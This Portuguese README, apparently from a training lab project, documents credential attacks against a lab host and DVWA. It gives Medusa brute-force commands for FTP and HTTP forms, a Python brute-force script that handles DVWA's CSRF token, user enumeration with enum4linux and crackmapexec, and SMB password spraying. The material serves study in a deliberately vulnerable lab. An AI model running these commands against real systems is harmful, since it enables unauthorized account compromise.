## Brutefroce em FTP com Medusa

Validar se o serviço FTP aceita credenciais fracas/padrão.

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f
```

Parâmetros usados:

- `-h` → host alvo
- `-U` / `-P` → wordlists de usuários e senhas
- `-M ftp` → módulo do protocolo FTP
- `-t 4` → 4 threads paralelas (evita sobrecarregar o serviço)
- `-f` → interrompe assim que encontrar a primeira credencial válida

---

## Automação de login no DVWA

O DVWA tem um módulo específico chamado **Brute Force** tendo três níveis de segurança o low, medium e high. É ideal para observar como mitigações impactam a eficácia do ataque.

### Opção A — Medusa com módulo `http`

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M http \
       -m DIR:/dvwa/vulnerabilities/brute \
       -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
       -t 4
```

### Opção B — Script Python próprio (`scripts/dvwa_bruteforce.py`)

Para entender o funcionamento por trás das ferramentas automatizadas, foi desenvolvido um script Python que:

- Faz login na página e captura o token CSRF (`user_token`) exigido pelo DVWA;
-  Envia requisições `POST` com cada combinação usuário/senha;
-  Identifica sucesso/falha analisando a resposta HTML (`"Login failed"`).

```bash
cd scripts
python3 dvwa_bruteforce.py
```

Observações por nível de segurança do DVWA:

| Nível | Comportamento observado |
|---|---|
| Low | Nenhuma proteção — força bruta tem 100% de eficácia |
| Medium | Pequeno delay via `sleep()` — ataque mais lento, mas ainda viável |
| High | Token CSRF + tempo de espera — exige adaptação do script/ferramenta |

---

## Password Spraying em SMB com enumeração de usuários

Enumeração de usuários via SMB:

```bash
enum4linux -U 192.168.56.20
```

ou com ferramentas mais modernas:

```bash
crackmapexec smb 192.168.56.20 --users
```

Com uma lista de usuários do sistema, foi aplicada o **password spraying** e testar poucas senhas comuns contra muitos usuários do que muitas senhas contra um único usuário.

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios_smb.txt \
       -p "senha123" \
       -M smbnt \
       -t 1
```



---

## Wordlists utilizadas

Disponíveis na pasta [`/wordlists`](./wordlists):

- `usuarios.txt` — usuários comuns/padrão testados
- `senhas.txt` — senhas fracas e padrões comuns

